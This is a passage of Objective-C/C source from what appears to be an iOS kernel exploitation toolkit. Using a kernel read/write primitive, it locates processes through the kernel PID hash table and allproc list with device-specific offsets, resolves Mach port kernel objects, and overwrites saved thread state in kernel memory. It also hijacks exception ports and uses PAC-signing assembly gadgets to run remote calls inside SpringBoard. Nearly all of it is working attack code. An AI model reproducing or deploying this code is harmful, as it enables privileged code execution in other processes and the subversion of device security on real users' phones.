              @"RC DUO THREADS tro_field off=0x%x value=0x%016llx",
              off, (unsigned long long)v);
        if (v == task) {
            TerminusResolvedThreadROTaskOffset = off;
            (void)KRWDuoRemoteCallOffsetsForCurrentTarget();
            RCLog(gRCProcFindLogger,
                  @"RC DUO THREADS tro_task_offset=0x%x tro=0x%016llx task=0x%016llx",
                  off, (unsigned long long)tro, (unsigned long long)task);
            return;
        }
    }
    RCLog(gRCProcFindLogger,
          @"RC DUO THREADS tro_task_offset_not_found tro=0x%016llx task=0x%016llx",
          (unsigned long long)tro, (unsigned long long)task);
}

static BOOL RCResolveProcByPID(pid_t wanted, uint64_t slide,
                               uint64_t *procOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    /* 24A446 pid hash path: the exact kernelcache hashes p_pid at
     * proc+0x60 with the same 0x7feb352d/0x846ca68b mixer, reads the
     * smr_hash descriptor at 0xb3a4208, and links buckets through
     * proc+0xa0 (so the smrq_slink is p_hash at +0xa0).  The allproc
     * guesstimate stays as a fallback only. */
    static uint64_t cachedSlide;
    static uint64_t cachedDescriptor;
    uint64_t descriptor = 0;
    if (cachedSlide == slide && cachedDescriptor != 0) {
        descriptor = cachedDescriptor;
    } else {
        if (!RCRead64(o->pid_hash_descriptor + slide, &descriptor, error,
                      @"PID hash descriptor")) return NO;
        cachedDescriptor = descriptor;
        cachedSlide = slide;
    }

    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        if (error) *error = RCError(21, @"invalid PID hash shift");
        return NO;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
        if (error) *error = RCError(22, @"invalid PID hash mask");
        return NO;
    }
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t index = RCPIDHash((uint32_t)wanted) & (uint32_t)mask;
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND pid_hash0 wanted=%d desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx index=0x%llx",
          wanted, (unsigned long long)descriptor, shift,
          (unsigned long long)mask, (unsigned long long)table,
          (unsigned long long)index);
    /* index+5>mask used to reject buckets near the end of the table even
     * though index<=mask is the only real bound.  On a fresh boot the hash
     * can land in the last 5 buckets; reject only out-of-range indices. */
    if (!RCIsKernelPointer(table) || index > mask) {
        if (error) *error = RCError(23, @"unsafe PID hash bucket");
        return NO;
    }

    uint64_t bucketAddr = table + index * sizeof(uint64_t);
    RCLog(gRCProcFindLogger,
          @"RC DUO PROC-FIND pid_hash wanted=%d desc=0x%016llx shift=%u mask=0x%llx table=0x%016llx index=0x%llx bucket=0x%016llx",
          wanted, (unsigned long long)descriptor, shift,
          (unsigned long long)mask, (unsigned long long)table,
          (unsigned long long)index, (unsigned long long)bucketAddr);
    uint64_t rawLink = 0;
    if (!RCRead64(bucketAddr, &rawLink, error,
                  @"PID hash bucket")) return NO;
    for (unsigned chain = 0; chain < 24 && rawLink; ++chain) {
        uint64_t link = RCPointerForAccess(rawLink);
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND pid_hash_chain wanted=%d chain=%u raw=0x%016llx link=0x%016llx",
              wanted, chain, (unsigned long long)rawLink,
              (unsigned long long)link);
        if (!RCIsKernelPointer(link) || link < o->proc_pid_hash_link) break;
        uint64_t proc = link - o->proc_pid_hash_link;
        uint32_t pid = UINT32_MAX;
        if (!RCRead32(proc + o->proc_pid, &pid, error, @"proc.p_pid")) {
            return NO;
        }
        if (pid == (uint32_t)wanted) {
            RCDeriveProcTaskOffset(proc);
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND pid_hash_hit wanted=%d proc=0x%016llx link=0x%016llx chain=%u",
                  wanted, (unsigned long long)proc, (unsigned long long)link,
                  chain);
            *procOut = proc;
            return YES;
        }
        if (!RCRead64(link, &rawLink, error, @"PID hash next")) return NO;
    }
    /* The runtime-verified allproc walk. */
allproc:
    {
        NSError *fallbackError = nil;
        uint64_t raw = 0;
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND wanted=%d slide=0x%016llx allproc=0x%016llx",
              wanted, (unsigned long long)slide,
              (unsigned long long)(o->allproc + slide));
        if (RCRead64(o->allproc + slide, &raw, &fallbackError,
                     @"allproc head")) {
            uint64_t proc = RCPointerForAccess(raw);
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND allproc_head=0x%016llx proc=0x%016llx",
                  (unsigned long long)raw, (unsigned long long)proc);
            if (RCIsKernelPointer(proc)) {
                uint64_t nextProbe = 0, prevProbe = 0;
                uint32_t pidProbe = UINT32_MAX;
                NSError *probeError = nil;
                BOOL nextOK = RCRead64(proc + o->proc_list_next,
                                       &nextProbe, &probeError,
                                       @"allproc first le_next");
                BOOL prevOK = RCRead64(proc + o->proc_list_next + 8,
                                       &prevProbe, &probeError,
                                       @"allproc first le_prev");
                BOOL pidOK = RCRead32(proc + o->proc_pid, &pidProbe,
                                      &probeError, @"allproc first pid");
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND head_fields next_ok=%d next=0x%016llx prev_ok=%d prev=0x%016llx pid_ok=%d pid=%u proc_pid_off=0x%x",
                      nextOK, (unsigned long long)nextProbe, prevOK,
                      (unsigned long long)prevProbe, pidOK, pidProbe,
                      o->proc_pid);
                RCDeriveProcTaskOffset(proc);
            }
            for (unsigned index = 0; index < 4096 &&
                 RCIsKernelPointer(proc); ++index) {
                uint32_t pid = UINT32_MAX;
                NSError *pidError = nil;
                if (!RCRead32(proc + o->proc_pid, &pid, &pidError,
                              @"allproc proc pid")) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND pid_read_failed index=%u proc=0x%016llx err=%@",
                          index, (unsigned long long)proc,
                          pidError.localizedDescription ?: @"?");
                    break;
                }
                if (index < 16) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND index=%u proc=0x%016llx pid=%u",
                          index, (unsigned long long)proc, pid);
                }
                if (pid == (uint32_t)wanted) {
                    *procOut = proc;
                    if (error) *error = nil;
                    return YES;
                }
                NSError *nextError = nil;
                if (!RCRead64(proc + o->proc_list_next, &raw, &nextError,
                              @"allproc next")) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_read_failed index=%u proc=0x%016llx err=%@",
                          index, (unsigned long long)proc,
                          nextError.localizedDescription ?: @"?");
                    break;
                }
                uint64_t next = RCPointerForAccess(raw);
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND index=%u next_raw=0x%016llx next=0x%016llx",
                      index, (unsigned long long)raw,
                      (unsigned long long)next);
                if (!raw) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_zero index=%u", index);
                    break;
                }
                if (next == proc) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_self index=%u", index);
                    break;
                }
                if (!RCIsKernelPointer(next)) {
                    RCLog(gRCProcFindLogger,
                          @"RC DUO PROC-FIND next_not_kernel index=%u", index);
                    break;
                }
                proc = next;
            }
        } else {
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND head_read_failed slide=0x%016llx allproc=0x%016llx err=%@",
                  (unsigned long long)slide,
                  (unsigned long long)(o->allproc + slide),
                  fallbackError.localizedDescription ?: @"?");
        }
    }

    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"PID %d was absent from its kernel hash bucket", wanted]);
    return NO;
}

/* Resolve a process by name from the PID hash table.  The iPhone16,2 /
 * 24A446 allproc slot is not known exactly, while the PID hash descriptor
 * below has already been verified on-device.  Read the complete bucket
 * array, then walk every bucket's p_hash chain.  A single transient worker
 * read failure previously truncated a chain (visited=370 after respring),
 * so each link/field read is retried and the whole pass is retried. */
static BOOL RCReadRetry(uint64_t address, void *value, size_t size,
                        unsigned attempts, NSError **error,
                        NSString *label) {
    NSError *lastError = nil;
    for (unsigned attempt = 0; attempt < attempts; ++attempt) {
        NSError *readError = nil;
        if (RCRead(address, value, size, &readError, label)) return YES;
        lastError = readError;
        if (attempt + 1 < attempts) usleep(2000);
    }
    if (error) *error = lastError ?: RCError(25, label);
    return NO;
}

static BOOL RCResolveProcByHashNamePass(const char *wanted, uint64_t slide,
                                        uint64_t *procOut, pid_t *pidOut,
                                        unsigned *visitedOut,
                                        unsigned *readErrorOut,
                                        unsigned *chainErrorOut,
                                        NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t descriptor = 0;
    if (!RCReadRetry(o->pid_hash_descriptor + slide, &descriptor,
                     sizeof(descriptor), 3, error,
                     @"PID hash descriptor")) return NO;
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3f);
    if (shift < 32 || shift > 63) {
        if (error) *error = RCError(21, @"invalid PID hash shift");
        return NO;
    }
    uint64_t mask = UINT64_MAX >> shift;
    if (mask < 7 || mask > 0x1ff || (mask & (mask + 1)) != 0) {
        if (error) *error = RCError(22, @"invalid PID hash mask");
        return NO;
    }
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    if (!RCIsKernelPointer(table)) {
        if (error) *error = RCError(23, @"unsafe PID hash table");
        return NO;
    }
    uint64_t buckets[512] = {0};
    size_t bucketCount = (size_t)mask + 1;
    if (!RCReadRetry(table, buckets, bucketCount * sizeof(uint64_t), 3,
                     error, @"PID hash bucket table")) return NO;

    unsigned visited = 0, readErrors = 0, chainErrors = 0;
    for (size_t bucket = 0; bucket < bucketCount; ++bucket) {
        uint64_t rawLink = buckets[bucket];
        for (unsigned chain = 0; chain < 64 && rawLink; ++chain) {
            uint64_t link = RCPointerForAccess(rawLink);
            if (!RCIsKernelPointer(link) ||
                link < o->proc_pid_hash_link) {
                ++chainErrors;
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND name_hash_chain_invalid wanted=%s bucket=%zu chain=%u raw=0x%016llx link=0x%016llx",
                      wanted, bucket, chain,
                      (unsigned long long)rawLink,
                      (unsigned long long)link);
                break;
            }
            uint64_t proc = link - o->proc_pid_hash_link;
            ++visited;
            char name[17] = {0};
            uint32_t pid = 0;
            NSError *fieldError = nil;
            BOOL nameOK = NO, pidOK = NO;
            for (unsigned retry = 0; retry < 3; ++retry) {
                nameOK = RCReadRetry(proc + o->proc_name, name,
                                     sizeof(name) - 1, 1, &fieldError,
                                     @"PID hash proc.p_comm");
                pidOK = RCReadRetry(proc + o->proc_pid, &pid,
                                    sizeof(pid), 1, &fieldError,
                                    @"PID hash proc.p_pid");
                if (nameOK && pidOK) break;
                usleep(2000);
            }
            if (!nameOK || !pidOK) {
                ++readErrors;
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND name_hash_field_failed wanted=%s proc=0x%016llx bucket=%zu chain=%u name_ok=%d pid_ok=%d err=%@",
                      wanted, (unsigned long long)proc, bucket, chain,
                      nameOK, pidOK,
                      fieldError.localizedDescription ?: @"?");
            } else if (strncmp(name, wanted, sizeof(name) - 1) == 0) {
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND name_hash_hit wanted=%s pid=%u proc=0x%016llx bucket=%zu chain=%u visited=%u",
                      wanted, pid, (unsigned long long)proc,
                      bucket, chain, visited);
                *procOut = proc;
                if (pidOut) *pidOut = (pid_t)pid;
                if (visitedOut) *visitedOut = visited;
                if (readErrorOut) *readErrorOut = readErrors;
                if (chainErrorOut) *chainErrorOut = chainErrors;
                return YES;
            }
            uint64_t next = 0;
            NSError *nextError = nil;
            if (!RCReadRetry(link, &next, sizeof(next), 3, &nextError,
                             @"PID hash next")) {
                ++readErrors;
                RCLog(gRCProcFindLogger,
                      @"RC DUO PROC-FIND name_hash_next_failed wanted=%s bucket=%zu chain=%u link=0x%016llx err=%@",
                      wanted, bucket, chain,
                      (unsigned long long)link,
                      nextError.localizedDescription ?: @"?");
                break;
            }
            rawLink = next;
        }
    }
    if (visitedOut) *visitedOut = visited;
    if (readErrorOut) *readErrorOut = readErrors;
    if (chainErrorOut) *chainErrorOut = chainErrors;
    if (error) *error = RCError(24, [NSString stringWithFormat:
        @"process %s was absent from PID hash (visited=%u)", wanted,
        visited]);
    return NO;
}

static BOOL RCResolveProcByHashName(const char *wanted, uint64_t slide,
                                    uint64_t *procOut, pid_t *pidOut,
                                    NSError **error) {
    NSError *lastError = nil;
    for (unsigned attempt = 1; attempt <= 3; ++attempt) {
        unsigned visited = 0, readErrors = 0, chainErrors = 0;
        NSError *passError = nil;
        if (RCResolveProcByHashNamePass(wanted, slide, procOut, pidOut,
                                        &visited, &readErrors, &chainErrors,
                                        &passError)) {
            return YES;
        }
        lastError = passError;
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND name_hash_miss wanted=%s attempt=%u/3 visited=%u read_errors=%u chain_errors=%u err=%@",
              wanted, attempt, visited, readErrors, chainErrors,
              passError.localizedDescription ?: @"?");
        if (attempt < 3) usleep(50000);
    }
    if (error) *error = lastError ?: RCError(24,
        [NSString stringWithFormat:@"process %s was absent from PID hash",
         wanted]);
    return NO;
}

static pid_t RCLivePIDByName(const char *wanted) {
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t len = 0;
    if (sysctl(mib, 4, NULL, &len, NULL, 0) != 0 || len == 0 ||
        len > 4 * 1024 * 1024) return -1;
    void *buf = malloc(len);
    if (!buf) return -1;
    if (sysctl(mib, 4, buf, &len, NULL, 0) != 0) {
        free(buf);
        return -1;
    }
    pid_t found = -1;
    size_t count = len / sizeof(struct kinfo_proc);
    struct kinfo_proc *kp = (struct kinfo_proc *)buf;
    for (size_t i = 0; i < count; ++i) {
        if (strncmp(kp[i].kp_proc.p_comm, wanted, 16) == 0) {
            found = kp[i].kp_proc.p_pid;
            break;
        }
    }
    free(buf);
    return found;
}

static BOOL RCResolveProcByName(const char *wanted, uint64_t slide,
                                uint64_t *procOut, pid_t *pidOut,
                                NSError **error) {
    if (!wanted || !*wanted) {
        if (error) *error = RCError(24, @"invalid process name");
        return NO;
    }
    /* Prefer the public process list to get SpringBoard's PID, then use the
     * already verified PID hash lookup.  This avoids allproc entirely. */
    pid_t livePid = RCLivePIDByName(wanted);
    if (livePid > 1) {
        NSError *pidError = nil;
        if (RCResolveProcByPID(livePid, slide, procOut, &pidError)) {
            RCLog(gRCProcFindLogger,
                  @"RC DUO PROC-FIND name_live_hit wanted=%s pid=%d proc=0x%016llx source=kern.proc.all",
                  wanted, livePid, (unsigned long long)*procOut);
            if (pidOut) *pidOut = livePid;
            return YES;
        }
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND name_live_miss wanted=%s pid=%d source=kern.proc.all err=%@",
              wanted, livePid,
              pidError.localizedDescription ?: @"?");
    } else {
        RCLog(gRCProcFindLogger,
              @"RC DUO PROC-FIND name_live_unavailable wanted=%s source=kern.proc.all",
              wanted);
    }
    /* Sandboxed launch may hide other processes from kern.proc.all.  Fall
     * back to a bounded walk of the PID hash chains when the fast path is
     * unavailable. */
    return RCResolveProcByHashName(wanted, slide, procOut, pidOut, error);
}

static _Atomic int32_t gRCDuoTargetPIDOverride = -1;

void RCDuoSetTargetPID(pid_t pid) {
    atomic_store(&gRCDuoTargetPIDOverride, (int32_t)pid);
}

static pid_t RCTargetPIDFromArguments(void) {
    int32_t overridePID = atomic_load(&gRCDuoTargetPIDOverride);
    if (overridePID > 1) return (pid_t)overridePID;
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [arguments indexOfObject:@"--rc-target-pid"];
    if (index == NSNotFound || index + 1 >= arguments.count) return -1;
    NSInteger value = arguments[index + 1].integerValue;
    return value > 1 && value <= INT32_MAX ? (pid_t)value : -1;
}

static void RCTargetNameFromArguments(const char *fallback,
                                      char *output, size_t outputSize) {
    if (!output || outputSize == 0) return;
    const char *name = (fallback && *fallback) ? fallback : "SpringBoard";
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    NSUInteger index = [arguments indexOfObject:@"--rc-target-name"];
    if (index != NSNotFound && index + 1 < arguments.count) {
        const char *argument = arguments[index + 1].UTF8String;
        if (argument && *argument) name = argument;
    }
    snprintf(output, outputSize, "%s", name);
}

static BOOL RCResolvePortKobject(uint64_t selfTask, mach_port_t name,
                                 uint64_t *threadOut, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0;
    if (!RCReadPointer(selfTask + o->task_itk_space, &space, error,
                       @"task.itk_space")) return NO;
    uint64_t rawTable = 0;
    if (!RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        RCLog(gRCProcFindLogger,
              @"RC DUO IPC invalid_table space=0x%016llx raw_table=0x%016llx task_itk_space=0x%x ipc_space_table=0x%x",
              (unsigned long long)space, (unsigned long long)rawTable,
              o->task_itk_space, o->ipc_space_table);
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint64_t port = 0;
    if (!RCReadPointer(entry + o->ipc_entry_object, &port, error,
                       @"ipc_entry.ie_object")) return NO;
    uint64_t rawKobject = 0;
    if (!RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"ipc_port.ip_kobject")) return NO;
    uint64_t thread = RCPointerForAccess(rawKobject);
    if (!RCIsKernelPointer(thread)) {
        if (error) *error = RCError(29, @"invalid thread kobject");
        return NO;
    }
    *threadOut = thread;
    return YES;
}

static mach_port_t RCCreateExceptionPort(NSError **error) {
    mach_port_options_t options = {0};
    options.flags = MPO_INSERT_SEND_RIGHT | MPO_EXCEPTION_PORT;
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0,
                                           &port);
    if (kr != KERN_SUCCESS && error) {
        *error = RCError(30, [NSString stringWithFormat:
            @"mach_port_construct failed: 0x%x", kr]);
    }
    return kr == KERN_SUCCESS ? port : MACH_PORT_NULL;
}

static void RCDestroyPort(mach_port_t port) {
    if (MACH_PORT_VALID(port)) mach_port_destroy(mach_task_self(), port);
}

static BOOL RCWaitException(mach_port_t port, RCDuoExceptionMessage *message,
                            mach_msg_timeout_t timeout, NSError **error,
                            NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head,
        options, 0, sizeof(*message), port, timeout,
        MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(31, [NSString stringWithFormat:
        @"%@ exception wait failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCReplyException(RCDuoExceptionMessage *message,
                             const RCDuoThreadState *state,
                             NSError **error, NSString *label) {
    RCDuoExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.flavor = ARM_THREAD_STATE64;
    reply.newStateCount = ARM_THREAD_STATE64_COUNT;
    reply.state = *state;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(32, [NSString stringWithFormat:
        @"%@ exception reply failed: 0x%x", label, kr]);
    return NO;
}

static BOOL RCWaitDefaultException(mach_port_t port,
                                   RCDuoDefaultExceptionMessage *message,
                                   mach_msg_timeout_t timeout,
                                   NSError **error, NSString *label) {
    memset(message, 0, sizeof(*message));
    mach_msg_option_t options = MACH_RCV_MSG;
    if (timeout != MACH_MSG_TIMEOUT_NONE) options |= MACH_RCV_TIMEOUT;
    kern_return_t kr = mach_msg(&message->head, options, 0,
        sizeof(*message), port, timeout, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(91, [NSString stringWithFormat:
            @"%@ default exception wait failed: 0x%x", label, kr]);
        return NO;
    }
    BOOL valid = (message->head.msgh_bits & MACH_MSGH_BITS_COMPLEX) != 0 &&
        message->body.msgh_descriptor_count == 2 &&
        message->thread.type == MACH_MSG_PORT_DESCRIPTOR &&
        message->task.type == MACH_MSG_PORT_DESCRIPTOR &&
        MACH_PORT_VALID(message->thread.name) &&
        MACH_PORT_VALID(message->task.name) &&
        message->codeCount <= 2;
    if (!valid) {
        if (error) *error = RCError(92, [NSString stringWithFormat:
            @"%@ malformed default exception message id=%d size=%u descriptors=%u codes=%u",
            label, message->head.msgh_id, message->head.msgh_size,
            message->body.msgh_descriptor_count, message->codeCount]);
        return NO;
    }
    return YES;
}

static BOOL RCReplyDefaultException(RCDuoDefaultExceptionMessage *message,
                                    kern_return_t result,
                                    NSError **error, NSString *label) {
    RCDuoDefaultExceptionReply reply = {0};
    reply.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply.head.msgh_size = sizeof(reply);
    reply.head.msgh_remote_port = message->head.msgh_remote_port;
    reply.head.msgh_id = message->head.msgh_id + 100;
    reply.ndr = message->ndr;
    reply.retCode = result;
    kern_return_t kr = mach_msg(&reply.head, MACH_SEND_MSG, sizeof(reply), 0,
                                MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE,
                                MACH_PORT_NULL);
    if (kr == KERN_SUCCESS) return YES;
    if (error) *error = RCError(93, [NSString stringWithFormat:
        @"%@ default exception reply failed: 0x%x", label, kr]);
    return NO;
}

static void RCReleaseDefaultExceptionRights(
    RCDuoDefaultExceptionMessage *message) {
    if (MACH_PORT_VALID(message->thread.name)) {
        mach_port_deallocate(mach_task_self(), message->thread.name);
        message->thread.name = MACH_PORT_NULL;
    }
    if (MACH_PORT_VALID(message->task.name)) {
        mach_port_deallocate(mach_task_self(), message->task.name);
        message->task.name = MACH_PORT_NULL;
    }
}

static BOOL RCReadSavedStateSparse(uint64_t kernelThread,
                                   uint64_t *savedStateAddress,
                                   RCDuoSavedStateHead *head,
                                   RCDuoSavedStateTail *tail,
                                   NSError **error, NSString *label) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t address = 0;
    if (!RCReadPointer(kernelThread + o->thread_machine_user_state,
                       &address, error,
                       [label stringByAppendingString:@" pointer"]) ||
        !RCRead(address, head, sizeof(*head), error,
                [label stringByAppendingString:@" head"]) ||
        !RCRead(address + offsetof(RCDuoSavedState64, x[28]),
                tail, sizeof(*tail), error,
                [label stringByAppendingString:@" tail"])) {
        return NO;
    }
    if (head->flavor != 0x15) {
        if (error) *error = RCError(94, [NSString stringWithFormat:
            @"%@ had saved-state flavor 0x%x at 0x%016llx",
            label, head->flavor, address]);
        return NO;
    }
    *savedStateAddress = address;
    return YES;
}

static BOOL RCSparseSavedStateMatchesThreadState(
    const RCDuoSavedStateHead *head,
    const RCDuoSavedStateTail *tail,
    const RCDuoThreadState *threadState) {
    /* machine_thread_get_state exports authenticated pointer fields, while
     * the in-kernel ARM_SAVED_STATE64 keeps their canonical user VAs. */
    return head->x0 == threadState->x[0] &&
        tail->x28 == threadState->x[28] &&
        tail->fp == (threadState->fp & kDuoUserVAMask) &&
        tail->lr == (threadState->lr & kDuoUserVAMask) &&
        tail->sp == (threadState->sp & kDuoUserVAMask) &&
        tail->pc == (threadState->pc & kDuoUserVAMask) &&
        tail->cpsr == threadState->cpsr;
}

static BOOL RCWriteSavedStateWord(uint64_t address, uint64_t value,
                                  NSError **error, NSString *label) {
    BOOL wrote = NO;
    if (gRCDuoWorkerIO) {
        NSError *workerError = nil;
        wrote = RCDuoWorkerIOWrite(gRCDuoWorkerIO, address,
                                   &value, sizeof(value),
                                   &workerError);
        if (!wrote && error) *error = RCError(95,
            [NSString stringWithFormat:
                @"%@ worker write at 0x%016llx failed: %@",
                label, address,
                workerError.localizedDescription ?: @"unknown"]);
    } else {
        int status = krw_kwritebuf(address, &value, sizeof(value));
        wrote = status == KRWStatusOK;
        if (!wrote && error) *error = RCError(status,
            [NSString stringWithFormat:
                @"%@ write at 0x%016llx failed: %@",
                label, address,
                krw_last_error().length ? krw_last_error() : @"unknown"]);
    }
    if (!wrote) return NO;
    uint64_t readback = 0;
    if (!RCRead(address, &readback, sizeof(readback), error,
                [label stringByAppendingString:@" readback"])) return NO;
    if (readback != value) {
        if (error) *error = RCError(96, [NSString stringWithFormat:
            @"%@ readback mismatch expected=0x%016llx got=0x%016llx",
            label, value, readback]);
        return NO;
    }
    return YES;
}

static BOOL RCExceptionIsInjectedGuard(const RCDuoExceptionMessage *message,
                                       uint64_t guardCode) {
    if (!message || message->exception != EXC_GUARD ||
        message->codeCount < 1) return NO;
    uint64_t observed = message->code[0];
    return observed == guardCode ||
        ((observed >> 61) == GUARD_TYPE_MACH_PORT &&
         (observed & UINT64_C(0xffffffff)) == UINT64_C(0xf503));
}

__attribute__((naked, noinline))
static void RCDuoPACPairGadget(void) {
    __asm__ volatile(
        ".long 0xdac10230\n" /* pacia x16, x17 */
        ".long 0xdac102b4\n" /* pacia x20, x21 */
        "str x16, [x22]\n"
        "str x20, [x22, #8]\n"
        ".long 0xaa1003e0\n" /* mov x0, x16 */
        "ret\n");
}

__attribute__((naked, noinline))
static void RCDuoPACReturnTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}

static uint64_t RCLocalPACIA(uint64_t value, uint64_t modifier) {
    uint64_t result = value & kDuoUserVAMask;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac10230\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static BOOL RCDyldSlideForAddress(const void *address, intptr_t *slideOut) {
    if (!address || !slideOut) return NO;
    Dl_info info = {0};
    if (dladdr(address, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t imageCount = _dyld_image_count();
    for (uint32_t index = 0; index < imageCount; ++index) {
        if ((const void *)_dyld_get_image_header(index) == info.dli_fbase) {
            *slideOut = _dyld_get_image_vmaddr_slide(index);
            return YES;
        }
    }
    return NO;
}

static BOOL RCReadProcessIdentity(pid_t pid, RCDuoProcBSDInfo *identity,
                                  int *queryError) {
    if (!identity) return NO;
    memset(identity, 0, sizeof(*identity));
    errno = 0;
    int copied = proc_pidinfo(pid, RCProcPIDTBSDInfo, 0, identity,
                              (int)sizeof(*identity));
    if (queryError) *queryError = errno;
    return copied == (int)sizeof(*identity) && identity->pid == (uint32_t)pid;
}

static NSString *RCProcessIdentityName(const RCDuoProcBSDInfo *identity) {
    if (!identity) return @"";
    char name[sizeof(identity->name) + 1] = {0};
    memcpy(name, identity->name, sizeof(identity->name));
    if (!name[0]) {
        memcpy(name, identity->command, sizeof(identity->command));
    }
    return [NSString stringWithUTF8String:name] ?: @"";
}

static BOOL RCProcessIdentityIsLiveSpringBoard(
    const RCDuoProcBSDInfo *identity,
    const RCDuoProcBSDInfo *expected) {
    if (!identity || identity->status == SZOMB ||
        (identity->flags & RCProcFlagInExit) != 0 ||
        ![RCProcessIdentityName(identity) isEqualToString:@"SpringBoard"]) {
        return NO;
    }
    return !expected ||
        (identity->pid == expected->pid &&
         identity->startSeconds == expected->startSeconds &&
         identity->startMicroseconds == expected->startMicroseconds);
}

static BOOL RCVerifyLiveSpringBoardIdentity(
    pid_t pid, const RCDuoProcBSDInfo *expected,
    NSError **error, NSString *label) {
    RCDuoProcBSDInfo current = {0};
    int queryError = 0;
    if (RCReadProcessIdentity(pid, &current, &queryError)) {
        if (RCProcessIdentityIsLiveSpringBoard(&current, expected))
            return YES;
        if (error) *error = RCError(210, [NSString stringWithFormat:
            @"%@ process identity changed for pid %d",
            label, pid]);
        return NO;
    }
    /* A sandboxed app may be denied PROC_PIDTBSDINFO for SpringBoard.
     * kill(pid, 0) still distinguishes the original live PID (EPERM) from
     * a PID that exited (ESRCH), without touching a potentially stale kernel
     * allocation.  PID reuse cannot occur during this bounded call window. */
    errno = 0;
    int existence = kill(pid, 0);
    int existenceError = errno;
    if (existence == 0 || existenceError == EPERM) return YES;
    if (error) *error = RCError(210, [NSString stringWithFormat:
        @"%@ process identity changed for pid %d (proc_pidinfo=%d kill=%d)",
        label, pid, queryError, existenceError]);
    return NO;
}

static void RCLogAddressMetadata(krw_log_block_t logger, NSString *label,
                                 const void *address) {
    Dl_info info = {0};
    intptr_t slide = 0;
    BOOL described = address && dladdr(address, &info) != 0;
    BOOL hasSlide = described && RCDyldSlideForAddress(address, &slide);
    uint64_t value = (uint64_t)(uintptr_t)address & kDuoUserVAMask;
    uint64_t base = (uint64_t)(uintptr_t)info.dli_fbase & kDuoUserVAMask;
    RCLog(logger,
        @"RC DUO SIGNAL_ADDRESS %@=0x%016llx image=%s base=0x%016llx image_offset=0x%llx symbol=%s symbol_offset=0x%llx slide=%@0x%llx",
        label, value, described && info.dli_fname ? info.dli_fname : "none",
        base, described && value >= base ? value - base : 0,
        described && info.dli_sname ? info.dli_sname : "none",
        described && info.dli_saddr &&
            value >= ((uint64_t)(uintptr_t)info.dli_saddr & kDuoUserVAMask) ?
            value - ((uint64_t)(uintptr_t)info.dli_saddr & kDuoUserVAMask) : 0,
